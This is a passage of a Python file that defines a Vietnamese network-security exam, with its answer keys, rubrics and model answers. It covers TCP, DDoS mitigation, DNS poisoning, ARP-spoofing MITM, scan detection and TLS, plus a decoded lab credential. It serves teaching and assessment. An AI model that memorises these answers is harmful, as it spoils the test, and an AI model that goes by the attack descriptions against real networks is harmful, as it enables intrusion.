# -*- coding: utf-8 -*-
"""ĐỀ 03 – Network Security (Anti-DDoS · WAF · Firewall · Linux networking), bám sát JD Network Security VCS."""
from content import (COMMON_RULES, SCRIPT_RUBRIC, _read, codebug, contains, exact, inp, mcq, regex, script, section,
                     short, tokset)

GOALS = {
    'p1': 'Mạng lõi & giao thức, Linux networking/container, TLS – hiểu bản chất chứ không chỉ cấu hình.',
    'p2': 'Đọc PCAP & log thực chiến: scan, ARP spoofing, SYN flood, HTTP flood, false positive/negative của WAF.',
    'p3': 'Review cấu hình/code thiết bị biên & thiết kế Anti-DDoS nhiều lớp.',
    'p4': 'Script phân tích log lớn, xuất blocklist & gọi API chặn.',
}

SCRIPT03 = """Viết script **Python hoặc Bash** nhận đầu vào `part4_flood_access.log` (tải ở trên — <<S_TOTAL>> dòng Nginx, có lẫn dòng hỏng), định dạng
`IP - - [dd/Mon/YYYY:HH:MM:SS +0700] "METHOD PATH HTTP/1.1" STATUS BYTES "REF" "UA" rt=SECONDS`.

1. **Phát hiện flood:** đếm **mọi request** (bất kể status) theo IP. Gắn cờ IP có **> N request** (mặc định **N = 100**) trong **bất kỳ cửa sổ trượt 60 giây** (nửa mở).
2. **Endpoint quá tải:** path (bỏ query string) có **≥ 50** phản hồi thuộc {429, 500, 502, 503, 504}, kèm số lượng theo mã.
3. **Xuất `report.json`** cùng schema Đề 01/02 (trường `max_errors_in_window` = số request lớn nhất trong cửa sổ, `total_errors` = tổng request của IP) **và thêm** khóa `"blocklist": ["ip", ...]`; đồng thời ghi `blocklist.txt` mỗi dòng một IP.
4. **(Tự động hóa)** Tùy chọn `--push URL`: gọi API `POST {"action":"block","ttl_seconds":3600,"ips":[...]}` với token lấy từ **biến môi trường** (không hard-code); mặc định chạy **dry-run**. Lỗi mạng không được làm mất report.
5. Dòng hỏng → `malformed`, không crash; đọc **streaming**; `window_start` theo UTC `YYYY-MM-DDTHH:MM:SSZ`.

Dán script vào ô bên dưới; chạy trên máy rồi dán `report.json` vào ô **Kiểm tra report**."""


def exam03():
    p1 = [
        section('s11', 'A. Mạng lõi & Giao thức (10 điểm)'),
        mcq('q1', 1, 'TCP', 'Trong Wireshark thấy server liên tục gửi **[TCP ZeroWindow]**, client gửi **[TCP ZeroWindowProbe]**, sau đó tốc độ tải gần như bằng 0. Nguyên nhân gốc thường là gì?',
            ['Bộ đệm nhận của server đầy do ứng dụng phía server đọc chậm (flow control)',
             'Đường truyền nghẽn nên router chèn ZeroWindow để client giảm tốc (congestion control)',
             'Bộ đệm gửi của client đầy vì mạng mất gói, client phải chờ ACK rồi mới gửi tiếp',
             'Firewall giữa đường ép Window về 0 vì phát hiện hành vi quét cổng của client'],
            0, '**Flow control** (receive window – rwnd) bảo vệ **bên nhận**; **congestion control** (cwnd) bảo vệ **mạng**. Cửa sổ gửi thực tế = min(rwnd, cwnd). ZeroWindow ⇒ ứng dụng/đĩa bên nhận chậm. Kẻ tấn công cũng lạm dụng: **Sockstress**/kết nối quảng bá window 0 để giữ tài nguyên server.' + '\n\n**Vì sao các phương án khác sai:** Router không sửa trường Window – nghẽn mạng được xử lý bằng **cwnd** phía gửi (không hiện ra thành ZeroWindow); ZeroWindow do **bên quảng bá** (server) gửi, phản ánh buffer **nhận** của nó.'),
        mcq('q2', 1, 'TCP', 'Bên gửi nhận **3 duplicate ACK** cho cùng một segment. TCP (Reno/NewReno) phản ứng thế nào, khác gì so với **RTO timeout**?',
            ['3 dup-ACK → fast retransmit, cwnd giảm ~½; RTO timeout → cwnd về 1 MSS, slow start lại',
             '3 dup-ACK → cwnd về 1 MSS, slow start lại; RTO timeout → fast retransmit, cwnd giảm ~½',
             '3 dup-ACK → gửi lại cả cửa sổ (go-back-N); RTO timeout → reset kết nối bằng RST',
             'Cả hai chỉ gửi lại segment bị mất, cwnd giữ nguyên vì mất gói không do nghẽn mạng'],
            0, 'Wireshark: `tcp.analysis.retransmission`, `tcp.analysis.duplicate_ack`, `tcp.analysis.fast_retransmission`. Retransmission tăng đột biến trên một uplink thường do **packet loss** (link nghẽn, QoS drop, duplex mismatch). CUBIC/BBR là các thuật toán hiện đại trên Linux.' + '\n\n**Vì sao các phương án khác sai:** Phương án 2 đảo ngược hai trường hợp; TCP hiện đại dùng SACK, không go-back-N và không reset khi timeout; TCP Reno/CUBIC **coi mất gói là tín hiệu nghẽn** nên luôn giảm cwnd.'),
        mcq('q3', 1, 'TCP', 'Reverse proxy Nginx có **~28 000 socket TIME_WAIT** tới backend và log lỗi `connect() failed (99: Cannot assign requested address)`. Giải thích và xử lý?',
            ['Bên chủ động đóng giữ TIME_WAIT → cạn cổng ephemeral; dùng keepalive upstream',
             'Backend bị SYN flood nên từ chối kết nối mới; cần bật SYN cookies trên máy chủ backend',
             'Bên bị động đóng giữ TIME_WAIT → backend phải giảm tcp_fin_timeout để giải phóng',
             'Proxy cạn file descriptor do log quá lớn; tăng ulimit -n và xoay vòng log Nginx'],
            0, '4-way teardown: FIN → ACK → FIN → ACK; bên gửi FIN trước vào **TIME_WAIT** (đảm bảo ACK cuối tới nơi & gói cũ không lẫn vào kết nối mới). Nginx: `upstream { keepalive 64; }` + `proxy_http_version 1.1; proxy_set_header Connection "";`.' + '\n\n**Vì sao các phương án khác sai:** Lỗi 99 `EADDRNOTAVAIL` là cạn **địa chỉ/cổng nguồn**, không phải SYN flood hay fd (fd cạn là lỗi 24); TIME_WAIT thuộc bên **chủ động** đóng; `tcp_fin_timeout` chỉnh FIN_WAIT_2, không phải TIME_WAIT. Xử lý đầy đủ: keepalive upstream, mở rộng `ip_local_port_range`, thêm IP nguồn, `tcp_tw_reuse`.'),
        mcq('q4', 1, 'L2', 'Kẻ tấn công ở VLAN 10 (cũng là **native VLAN** của trunk) gửi frame gắn **hai thẻ 802.1Q** (ngoài: 10, trong: 20). Đây là tấn công gì và cách chặn?',
            ['VLAN hopping double tagging; đổi native VLAN sang VLAN không dùng và tắt DTP',
             'Switch spoofing qua DTP; bật BPDU Guard trên mọi cổng access để chặn trunk giả',
             'MAC flooding làm switch thành hub; bật Port Security giới hạn số MAC mỗi cổng',
             'STP root takeover; bật Root Guard trên cổng trunk để giữ nguyên root bridge'],
            0, '802.1Q chèn 4 byte (TPID 0x8100 + PCP + DEI + **VLAN ID 12 bit** → 4094 VLAN). Biến thể khác: **switch spoofing** qua DTP. Bảo vệ L2 khác: **BPDU Guard/Root Guard** (STP), **Port Security** (MAC flooding), **DHCP Snooping + Dynamic ARP Inspection** (ARP spoofing).' + '\n\n**Vì sao các phương án khác sai:** Hai thẻ 802.1Q là dấu hiệu **double tagging** (switch spoofing dùng DTP, không cần 2 thẻ; BPDU Guard chống STP, không chống DTP); MAC flooding và STP takeover không liên quan thẻ VLAN. Chặn thêm: `vlan dot1q tag native`, `switchport nonegotiate`, access port cố định.'),
        mcq('q5', 1, 'BGP/DDoS', 'Dải `203.0.113.10/32` của khách hàng bị volumetric DDoS 300 Gbps làm nghẽn uplink. So sánh **BGP RTBH** và **BGP Flowspec**?',
            ['RTBH drop toàn bộ traffic tới /32 (cứu mạng, mất IP nạn nhân); Flowspec (RFC 8955) lọc theo proto/port/src',
             'RTBH chỉ drop traffic UDP tới /32; Flowspec chuyển toàn bộ traffic sang scrubbing center qua đường GRE',
             'Flowspec drop toàn bộ traffic tới /32; RTBH lọc theo proto/port/src tại router biên',
             'Cả hai đều chuyển traffic sang scrubbing center rồi trả traffic sạch về qua GRE/MPLS'],
            0, 'Phương án thứ ba: **chuyển hướng (diversion) sang scrubbing center** bằng BGP (quảng bá prefix cụ thể hơn, vd /24), lọc sạch rồi trả về qua **GRE/MPLS**. Volumetric vượt dung lượng uplink thì **phải xử lý ở upstream** – thiết bị on-prem vô dụng.' + '\n\n**Vì sao các phương án khác sai:** RTBH không phân biệt giao thức; phương án 3 đảo ngược hai cơ chế; chuyển sang scrubbing là **BGP diversion** (cơ chế thứ ba), không phải RTBH hay Flowspec.'),
        mcq('q6', 1, 'DNS', 'Đặc điểm của **DNS amplification** (và cách nhận diện trên NetFlow)?',
            ['Query nhỏ giả IP nguồn = nạn nhân gửi tới open resolver; NetFlow thấy UDP sport 53 gói lớn',
             'Query nhỏ giả IP nguồn = resolver gửi thẳng tới nạn nhân; NetFlow thấy UDP dport 53 gói lớn',
             'Hàng triệu query subdomain ngẫu nhiên tới authoritative; NetFlow thấy TCP 53 tăng vọt',
             'Response giả đầu độc cache resolver; NetFlow thấy nhiều gói UDP sport 53 trùng TXID'],
            0, 'Hệ số khuếch đại: DNS ~28–54×, NTP `monlist` ~556×, **Memcached UDP 11211** tới ~51 000×. Phòng thủ: BCP38 (chống giả mạo IP nguồn), tắt open resolver/rate-limit (RRL), Flowspec chặn `udp src port 53/123/11211` tới nạn nhân.' + '\n\n**Vì sao các phương án khác sai:** Response khuếch đại đến nạn nhân với **source port 53** (không phải dport); phương án 3 là **random subdomain / water torture** nhắm vào authoritative; phương án 4 là cache poisoning, không phải DDoS khuếch đại.'),
        short('q7', 4, 'DNS/HTTP', 'Trình bày: (1) quá trình phân giải DNS đệ quy và ý nghĩa bản ghi **A/AAAA/CNAME/MX/TXT**; (2) cơ chế **DNS cache poisoning** (Kaminsky) và biện pháp phòng; (3) khác biệt chính **HTTP/1.1 – HTTP/2 – HTTP/3 (QUIC)** và ảnh hưởng tới thiết bị bảo mật.',
              [('Đệ quy: stub → recursive → root → TLD → authoritative, cache theo TTL; nêu đúng A/AAAA/CNAME/MX/TXT (SPF/DKIM/xác minh)', 1),
               ('Poisoning: giả mạo response khớp TXID 16 bit + port trước response thật; Kaminsky dùng subdomain ngẫu nhiên + glue/authority; phòng: random source port, 0x20, DNSSEC, không mở resolver', 1.5),
               ('HTTP/1.1 text, HOL blocking; HTTP/2 binary, multiplexing, HPACK (Rapid Reset CVE-2023-44487); HTTP/3 trên QUIC/UDP 443, TLS 1.3 tích hợp → firewall/WAF phải xử lý UDP 443 hoặc chặn để fallback', 1.5)],
              """### Đáp án mẫu
**DNS đệ quy:** client (stub) → **recursive resolver** → **root** (trả NS của `.vn`) → **TLD** (trả NS của domain) → **authoritative** (trả bản ghi) → resolver cache theo **TTL**.
- `A` IPv4 · `AAAA` IPv6 · `CNAME` bí danh (không đặt ở apex) · `MX` máy chủ mail (có priority) · `TXT` văn bản tùy ý: SPF, DKIM, DMARC, xác minh domain – và cũng là kênh **DNS tunneling**.

**Cache poisoning:** attacker gửi hàng loạt response giả tới resolver, đoán đúng **Transaction ID (16 bit)** + **cổng nguồn** trước khi response thật về. **Kaminsky (2008)**: hỏi subdomain ngẫu nhiên (`x123.bank.vn`) để có vô hạn lần thử và chèn bản ghi **authority/glue** chiếm cả zone.
Phòng: **random source port** (+16 bit entropy), **0x20 encoding** (đảo hoa/thường), **DNSSEC** (ký số – resolver validate), giới hạn recursion cho mạng nội bộ, RRL.

**HTTP:**
- **1.1**: text, một request/kết nối tại một thời điểm → head-of-line blocking, nhiều kết nối song song.
- **2**: binary framing, **multiplexing** nhiều stream trên 1 kết nối TCP, HPACK, server push; lỗ hổng **Rapid Reset** (HEADERS + RST_STREAM liên tục, CVE-2023-44487) gây L7 DDoS.
- **3**: chạy trên **QUIC (UDP/443)**, TLS 1.3 tích hợp, không HOL ở tầng transport, 0-RTT, connection migration. Với bảo mật: firewall/IPS/WAF cũ không soi được QUIC → thường **chặn UDP/443** để trình duyệt fallback về HTTP/2 qua TCP, hoặc dùng thiết bị hỗ trợ QUIC; 0-RTT có nguy cơ **replay**."""),

        section('s12', 'B. Linux networking, Reverse proxy & Container (8 điểm)'),
        mcq('q8', 1, 'Linux', 'Trong đợt tấn công, `dmesg` trên firewall Linux liên tục báo `nf_conntrack: table full, dropping packet`. Cách xử lý đúng?',
            ['Bảng conntrack đầy: tăng nf_conntrack_max, giảm timeout, NOTRACK traffic không cần state',
             'Bảng ARP đầy: tăng net.ipv4.neigh.default.gc_thresh3 và chạy `ip neigh flush all` trên firewall',
             'Socket backlog đầy: tăng somaxconn và tcp_max_syn_backlog trên chính firewall',
             'Bảng định tuyến đầy: tăng route cache và giảm số route tĩnh đang khai báo'],
            0, 'Giám sát: `conntrack -S`, `conntrack -C`, `cat /proc/sys/net/netfilter/nf_conntrack_count`. Stateful firewall chính là **điểm yếu** trước flood vì mỗi gói SYN giả tạo một state.' + '\n\n**Vì sao các phương án khác sai:** Thông báo `nf_conntrack: table full` nói thẳng là bảng **connection tracking**; firewall chuyển tiếp gói không dùng socket backlog; ARP/route không liên quan. Bổ sung: tăng hashsize, đẩy lọc sớm (XDP/upstream).'),
        mcq('q9', 1, 'Linux', 'Nginx log báo `accept4() failed (24: Too many open files)` trong giờ cao điểm. Nguyên nhân và xử lý?',
            ['Cạn file descriptor: tăng worker_rlimit_nofile, LimitNOFILE và giảm keepalive_timeout',
             'Cạn inode trên phân vùng log: dọn /var/log và tăng số inode khi định dạng lại phân vùng',
             'Cạn cổng ephemeral: mở rộng ip_local_port_range và bật tcp_tw_reuse cho Nginx',
             'Cạn bộ nhớ worker: tăng worker_processes và giảm client_body_buffer_size'],
            0, 'Kiểm tra: `ls /proc/$(pgrep -o nginx)/fd | wc -l`, `cat /proc/<pid>/limits`, `ss -s`. Slowloris nhắm chính vào việc chiếm fd/worker connection.' + '\n\n**Vì sao các phương án khác sai:** Errno **24 = EMFILE** (quá số fd cho phép); cạn cổng là errno 99; hết inode/RAM cho lỗi khác (ENOSPC/ENOMEM).'),
        inp('q10', 1, 'Linux', 'Người dùng báo truy cập chậm, nghi mất gói ở một hop giữa đường. Công cụ dòng lệnh nào **kết hợp traceroute + ping liên tục** để đo **loss/latency theo từng hop**?',
            regex(r'\bmtr\b'), 'mtr (vd. `mtr -rwzc 100 <đích>`)',
            '`mtr -rwzc 100 host` (report, wide, ASN, 100 vòng). Lưu ý: loss chỉ ở một hop giữa nhưng các hop sau bình thường thường là router **giới hạn ICMP** (control-plane policing), không phải mất gói thật.', 'tên lệnh'),
        mcq('q11', 1, 'Container', 'Máy chủ bật UFW `deny incoming` nhưng container chạy `docker run -p 8080:80 nginx` vẫn **truy cập được từ Internet**. Vì sao?',
            ['Docker chèn DNAT + chain DOCKER ở FORWARD; traffic không qua INPUT mà UFW quản lý',
             'Docker mở cổng bằng UDP nên rule `deny incoming` (chỉ áp cho TCP) của UFW không khớp',
             'Container dùng mạng host nên cổng 8080 bind thẳng lên host, bỏ qua mọi rule iptables',
             'UFW chỉ áp dụng cho IPv6 khi Docker bật ip6tables, còn IPv4 do Docker quản lý riêng'],
            0, 'Network mode: **bridge** (docker0, NAT, mặc định), **host** (dùng chung network namespace với host – không NAT, hiệu năng cao, cách ly kém), **macvlan** (container có MAC/IP riêng trên LAN vật lý), **none**. Kiểm tra: `iptables -t nat -L DOCKER -n`, `docker network inspect bridge`.' + '\n\n**Vì sao các phương án khác sai:** `-p 8080:80` mặc định là TCP và UFW chặn cả TCP/UDP; mạng mặc định là **bridge** (với host network thì traffic lại đi qua INPUT và bị UFW chặn); UFW quản lý cả IPv4. Khắc phục: `-p 127.0.0.1:8080:80`, rule trong **DOCKER-USER**.'),
        mcq('q12', 1, 'TLS', 'TLS 1.3 khác TLS 1.2 ở điểm nào khiến **giải mã thụ động** (IDS giữ private key của server để decrypt traffic) không còn dùng được?',
            ['Bỏ trao đổi khóa RSA tĩnh, chỉ còn (EC)DHE → forward secrecy; giải mã inline',
             'Mã hóa trường SNI theo mặc định → IDS không biết domain nên không chọn được private key',
             'Bắt buộc chứng chỉ ECDSA → private key RSA của server không còn tác dụng giải mã',
             'Mã hóa luôn header TCP → IDS không ghép được luồng để áp khóa giải mã thụ động'],
            0, 'TLS 1.3: handshake 1-RTT (0-RTT tùy chọn), **mã hóa cả Certificate**, bỏ cipher yếu (RC4, CBC, SHA-1, RSA kx). **SNI** vẫn rõ (trừ khi dùng **ECH**) → firewall lọc theo domain dựa vào SNI. Ứng dụng có **certificate pinning** sẽ hỏng khi bị SSL inspection.' + '\n\n**Vì sao các phương án khác sai:** SNI vẫn gửi rõ (chỉ ẩn khi dùng **ECH**); TLS 1.3 vẫn cho phép chứng chỉ RSA (chữ ký RSA-PSS); header TCP không bị mã hóa (QUIC mới mã hóa phần lớn header).'),
        short('q13', 3, 'Linux', 'Website (Nginx reverse proxy → app) đột ngột chậm. Trình bày **quy trình chẩn đoán** trên Linux: lệnh/chỉ số cho băng thông, **PPS, CPS**, kết nối, CPU/RAM, conntrack/fd, và cách theo dõi liên tục bằng **Prometheus/Grafana/Zabbix**.',
              [('Mạng: `sar -n DEV 1` (rx/tx kB/s, **pps**), `ss -s`, `ss -tan state syn-recv | wc -l`, `nstat`/`netstat -s` (retrans, listen overflow), `iftop/nload`', 1),
               ('Hệ thống: `top/htop`, `vmstat 1` (r, si/so, wa, softirq), `mpstat -P ALL` (si cao do NIC), conntrack count, fd, nginx `stub_status` (active, accepts/s = **CPS**), `curl -w` đo TTFB', 1),
               ('Giám sát liên tục: node_exporter/nginx-exporter + Prometheus, dashboard Grafana (bps, pps, CPS, 5xx rate, p95 latency, conntrack %), Zabbix trigger, alert theo baseline', 1)],
              """### Đáp án mẫu
**1. Xác định tầng:** `curl -o /dev/null -s -w 'dns=%{time_namelookup} tcp=%{time_connect} tls=%{time_appconnect} ttfb=%{time_starttransfer}\\n' https://site` → chậm ở connect (mạng/SYN backlog) hay TTFB (app).
**2. Mạng:**
```bash
sar -n DEV 1          # rxpck/s, txpck/s (PPS), rxkB/s (băng thông)
ss -s; ss -tan state syn-recv | wc -l    # SYN_RECV tăng vọt → SYN flood
nstat -az | grep -Ei 'ListenOverflows|ListenDrops|RetransSegs|SyncookiesSent'
conntrack -C; sysctl net.netfilter.nf_conntrack_max
```
**3. Hệ thống:** `vmstat 1` (run queue, swap, iowait), `mpstat -P ALL 1` (%soft cao → ngắt mạng dồn 1 core → bật RSS/RPS), `top`, `ls /proc/<nginx>/fd | wc -l`, Nginx `stub_status` (accepts/handled/requests → **CPS, RPS**), log `rt` & `upstream_response_time`.
**4. Giám sát liên tục:** node_exporter + nginx exporter → **Prometheus** (`rate(node_network_receive_packets_total[1m])` = PPS, `rate(nginx_connections_accepted[1m])` = CPS), **Grafana** dashboard + Alertmanager theo baseline; hoặc **Zabbix** template + trigger. Với Anti-DDoS cần thêm **NetFlow/sFlow** để thấy top talker, protocol, port."""),

        section('s13', 'C. TLS, Mật mã & Phân biệt khái niệm (7 điểm)'),
        mcq('q14', 1, 'TLS', 'Firewall muốn chặn truy cập `*.bad-domain.example` qua HTTPS **không** giải mã TLS. Thông tin nào trong handshake giúp làm điều đó?',
            ['Trường SNI trong ClientHello (gửi rõ), kết hợp JA3/JA4 và IP đích',
             'Trường Host trong HTTP request, vì header HTTP gửi trước bắt tay TLS',
             'Common Name trong chứng chỉ server, vì TLS 1.3 gửi chứng chỉ dạng rõ',
             'Trường ALPN trong ClientHello, vì nó chứa tên miền client yêu cầu'],
            0, 'Wireshark: `tls.handshake.extensions_server_name contains "bad-domain"`. JA3/JA4 là **hash** fingerprint của ClientHello – hữu ích nhận diện malware/bot dù traffic mã hóa.' + '\n\n**Vì sao các phương án khác sai:** HTTP request đi **sau** handshake và bị mã hóa; TLS 1.3 **mã hóa** Certificate; ALPN chỉ chứa giao thức (`h2`, `http/1.1`), không chứa domain.'),
        mcq('q15', 1, 'VPN', 'So sánh **IPsec VPN** và **SSL/TLS VPN**?',
            ['IPsec tầng 3 (IKE UDP 500/4500, ESP), hợp site-to-site; SSL VPN chạy trên TLS/443, dễ qua NAT',
             'IPsec chạy trên TCP 443 nên dễ đi qua NAT; SSL VPN ở tầng 3 dùng ESP, hợp kết nối site-to-site',
             'IPsec dùng AH để mã hóa dữ liệu; SSL VPN chỉ xác thực người dùng, không mã hóa traffic',
             'IPsec chỉ hỗ trợ IPv6 và Windows; SSL VPN hỗ trợ mọi nền tảng nhưng không đi qua proxy'],
            0, 'AH (proto 51) chỉ xác thực, không mã hóa và không qua NAT được; NAT-T bọc ESP trong UDP 4500. SSL VPN appliance là mục tiêu tấn công lớn (nhiều CVE RCE trên thiết bị VPN biên) → vá nhanh, MFA, giám sát log.' + '\n\n**Vì sao các phương án khác sai:** Phương án 2 đảo ngược hai loại; **AH chỉ xác thực, không mã hóa** (ESP mới mã hóa); IPsec hỗ trợ IPv4/IPv6 trên mọi hệ điều hành, SSL VPN đi qua proxy HTTPS được.'),
        inp('q16', 1, 'Crypto', 'Trong log WAF có header `Authorization: Basic bm9jLmFkbWluOlZjc0BOb2MyMDI2IQ==`. Giá trị gốc là gì?',
            exact('noc.admin:Vcs@Noc2026!'), 'noc.admin:Vcs@Noc2026!',
            'Base64 là **encoding** – `echo bm9j... | base64 -d`. Credential xuất hiện trong log cũng là sự cố (log chứa secret) → cần mask header Authorization khi ghi log.', 'user:password'),
        short('q17', 4, 'Crypto', 'Phân biệt **Encoding (Base64)**, **Hashing (SHA-256, bcrypt/Argon2)**, **Encryption (AES-GCM, RSA)**, và giải thích vì sao lưu mật khẩu thiết bị/portal quản trị bằng `SHA256(password)` không salt là không an toàn.',
              [('Encoding: biểu diễn, không khóa, đảo ngược tự do (Basic Auth, payload WAF cần decode)', 0.5),
               ('Hashing: một chiều; SHA-256 cho toàn vẹn/IOC/HMAC; bcrypt/Argon2 cho mật khẩu', 1),
               ('Encryption: AES-GCM (AEAD, nonce duy nhất) vs RSA (trao đổi khóa/chữ ký), hybrid trong TLS', 1),
               ('Unsalted SHA-256: quá nhanh (GPU tỷ hash/s) + rainbow table + trùng mật khẩu lộ cùng hash; khắc phục Argon2id/bcrypt + salt (+ pepper)', 1.5)],
              """### Đáp án mẫu
- **Encoding** (Base64, URL-encode, hex): đổi cách biểu diễn, **không có khóa**, ai cũng đảo được → không phải bảo mật. Với WAF: phải **decode** (t:urlDecodeUni, t:base64Decode…) trước khi so khớp, attacker hay dùng encoding để né rule.
- **Hashing**: một chiều, độ dài cố định. SHA-256 dùng cho **toàn vẹn**, hash file **IOC**, chữ ký, **HMAC** (có khóa). Lưu mật khẩu cần hàm **chậm + salt**: Argon2id/bcrypt/scrypt.
- **Encryption**: hai chiều, cần khóa. **AES-GCM** (đối xứng, AEAD – vừa bảo mật vừa toàn vẹn, nonce không được lặp); **RSA/ECC** (bất đối xứng – trao đổi khóa, chữ ký). TLS = hybrid.
- **SHA256(password) không salt:** GPU tính hàng tỷ SHA-256/s → brute-force/dictionary rẻ; cùng mật khẩu ⇒ cùng hash → tra **rainbow table**, crack một lần lộ mọi tài khoản trùng. Khắc phục: **Argon2id** (memory-hard) hoặc **bcrypt cost ≥ 12**, salt ngẫu nhiên từng user, pepper trong HSM; migrate bằng rehash khi đăng nhập; bắt MFA cho portal quản trị thiết bị."""),
    ]

    p2 = [
        section('s21', 'A. Phân tích PCAP (15 điểm)',
                'Capture SPAN toàn switch segment `10.30.0.0/24` (NOC lab) ngày **10/12/2026**, **03:10–03:16 UTC**. Gateway `10.30.0.1`, web server `10.30.0.80`. '
                'Trong bảng tshark, cột Source/Destination của gói **ARP** là địa chỉ MAC. Thời gian trả lời theo **UTC** `HH:MM:SS`.\n\n'
                'Filter gợi ý tự tra: `arp`, `tcp.flags`, `eth.addr`, *Statistics → Conversations / IO Graph*.',
                ['pcap', 'pcap_summary']),
        inp('q18', 1, 'PCAP', 'IP nào thực hiện **quét cổng** tới `<<P_SRV>>`?', exact('<<P_XATK>>'), '<<P_XATK>>',
            'Từ <<P_XS>> đến <<P_XE>>: <<P_XN>> gói từ <<P_XATK>>, cổng nguồn cố định 61022, Win=1024.', 'x.x.x.x'),
        mcq('q19', 2, 'PCAP', 'Kỹ thuật quét là gì và cổng được kết luận **open|filtered** dựa trên điều gì?',
            ['Xmas scan: FIN+PSH+URG; cổng đóng trả RST, không phản hồi là open|filtered',
             'Xmas scan: FIN+PSH+URG; cổng mở trả RST, cổng không phản hồi là closed|filtered',
             'FIN scan: chỉ có cờ FIN; cổng đóng trả RST, cổng không phản hồi là open|filtered',
             'NULL scan: không có cờ nào; cổng mở trả SYN/ACK, cổng đóng không phản hồi gì'],
            0, 'Filter `tcp.flags.fin==1 && tcp.flags.push==1 && tcp.flags.urg==1` (hoặc `tcp.flags == 0x029`). Lấy danh sách cổng đích đã probe trừ đi cổng nguồn của các gói `[RST, ACK]` từ <<P_SRV>>.' + '\n\n**Vì sao các phương án khác sai:** Theo RFC 793, **cổng đóng** mới trả RST (phương án 2 đảo ngược); probe có đủ ba cờ FIN, PSH, URG chứ không chỉ FIN; NULL scan không bao giờ nhận SYN/ACK.'),
        inp('q20', 2, 'PCAP', 'Liệt kê các cổng **open|filtered** trên `<<P_SRV>>`.', tokset(['22', '80', '443']), '<<P_OPEN>>',
            '<<P_XN>> cổng bị probe, chỉ 3 cổng không có RST phản hồi.', '22, ...'),
        inp('q21', 2, 'PCAP', 'Phát hiện **ARP spoofing**. MAC address của kẻ tấn công là gì?', regex(r'^\s*00[:-]0c[:-]29[:-]6f[:-]1e[:-]99\s*$'), '<<P_ATK_MAC>>',
            'Filter `arp.opcode==2` → hàng loạt ARP reply **không ai hỏi** (gratuitous), mỗi 2 giây, tuyên bố `<<P_GW>> is at <<P_ATK_MAC>>` trong khi MAC thật của gateway là <<P_GW_MAC>>; Wireshark cảnh báo **duplicate use of IP detected**. Filter có sẵn: `arp.duplicate-address-detected`. MAC <<P_ATK_MAC>> chính là của <<P_ATK>> (xem ARP request đầu capture).', 'xx:xx:xx:xx:xx:xx'),
        inp('q22', 1, 'PCAP', 'Kẻ tấn công **giả mạo IP** nào để chặn bắt lưu lượng của nạn nhân `<<P_VICTIM>>` đi ra ngoài?', exact('<<P_GW>>'), '<<P_GW>> (default gateway)',
            'Đầu độc cả hai chiều: nói với nạn nhân "gateway là tôi" và nói với gateway "nạn nhân là tôi" → **MITM**.', 'x.x.x.x'),
        inp('q23', 2, 'PCAP', 'Trong thời gian bị MITM, nạn nhân đăng nhập một portal qua **HTTP không mã hóa**. Mật khẩu bị lộ là gì?', exact('Vcs@Noc2026!'), 'Vcs@Noc2026!  (username noc.admin)',
            'Filter `http.request.method=="POST"` → *Follow HTTP Stream*: `password=Vcs%40Noc2026%21` (URL-encoded → `Vcs@Noc2026!`). Mỗi gói xuất hiện **2 lần**: lần 1 đích MAC là attacker, lần 2 nguồn MAC là attacker và **TTL giảm 1** – bằng chứng gói đi vòng qua máy tấn công.', 'password'),
        inp('q24', 1, 'PCAP', 'ARP spoofing **bắt đầu** lúc mấy giờ (UTC)?', contains('<<P_SPOOF_START>>'), '<<P_SPOOF_START>>',
            'Gói ARP reply giả đầu tiên; kéo dài tới <<P_SPOOF_END>>. Phòng: **DHCP Snooping + Dynamic ARP Inspection** trên switch, static ARP cho gateway ở máy quan trọng, dùng HTTPS/HSTS, 802.1X.', 'HH:MM:SS'),
        inp('q25', 1, 'PCAP', 'Cuối capture có **SYN flood**. Mục tiêu là `IP:port` nào?', regex(r'^\s*10\.30\.0\.80\s*[:/ ]\s*443\s*$'), '<<P_SRV>>:443',
            'Từ <<P_FLOOD_START>> đến <<P_FLOOD_END>>: <<P_FLOOD_N>> gói SYN tới 443.', 'ip:port'),
        mcq('q26', 2, 'PCAP', 'Nhận định nào **đúng** về đợt SYN flood này?',
            ['Nguồn giả mạo ngẫu nhiên, backlog cạn sau 400 SYN/ACK; SYN cookies, chặn IP vô ích',
             'Nguồn là botnet thật đã bắt tay đủ; chặn 10 IP gửi nhiều SYN nhất là đủ dừng tấn công',
             'Nguồn giả mạo ngẫu nhiên, server trả RST cho mọi SYN; tăng tcp_synack_retries để chịu tải',
             'Nguồn là một IP đổi cổng liên tục; đây là Connect scan nên chỉ cần chặn IP quét đó'],
            0, '*Statistics → Endpoints* cho thấy hơn một nghìn IP nguồn khác nhau, mỗi IP 1 gói. Với SYN cookies, server **không lưu state** mà mã hóa thông tin vào ISN của SYN/ACK.' + '\n\n**Vì sao các phương án khác sai:** Không có gói ACK nào từ nguồn và mỗi IP chỉ gửi 1 SYN; server trả **SYN/ACK** (không phải RST) rồi im lặng; tăng `tcp_synack_retries` còn làm backlog giữ lâu hơn – phải **giảm**. Giảm thiểu: SYN cookies, tăng backlog, SYN proxy/Anti-DDoS upstream.'),
        inp('q27', 1, 'PCAP', 'Tốc độ SYN trung bình của đợt flood khoảng bao nhiêu **gói/giây** (pps)?', regex(r'^\D*(5[5-9]\d|6[0-4]\d|650)\D*$'), '≈ <<P_FLOOD_PPS>> pps',
            '<<P_FLOOD_N>> SYN / ~2 giây. *Statistics → IO Graph* (interval 100 ms) hoặc `tshark -q -z io,stat,1,"tcp.flags==0x002"`. Trong thực tế, đội Anti-DDoS theo dõi **PPS** chứ không chỉ bps: flood gói nhỏ làm sập thiết bị theo PPS trước khi đầy băng thông.', 'số'),

        section('s22', 'B. Log Nginx (HTTP flood) & WAF – OWASP CRS (15 điểm)',
                'Cổng tin tức `portal.lab` (Nginx + ModSecurity v3/CRS 4.8 làm reverse proxy/WAF, +0700) ngày **10/12/2026**. '
                'Access log định dạng `... "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent" rt=$request_time`. '
                'Lúc **14:13:00**, đội trực đã bật `limit_req` trả **429**. Đọc kỹ phần ghi chú vận hành ở đầu WAF log.',
                ['access', 'auth']),
        inp('q28', 1, 'Log', 'Endpoint bị **HTTP GET flood** là gì? (chỉ path)', contains('/search'), '/search',
            '`awk \'{print $7}\' access.log | cut -d? -f1 | sort | uniq -c | sort -rn | head` → `/search` chiếm áp đảo từ <<L_FLOOD_START>>–<<L_FLOOD_END>>.', '/path'),
        inp('q29', 1, 'Log', 'Có bao nhiêu **IP bot** tham gia flood (cùng UA, không referer, chỉ gọi /search)?', exact('<<L_BOT_N>>'), '<<L_BOT_N>>',
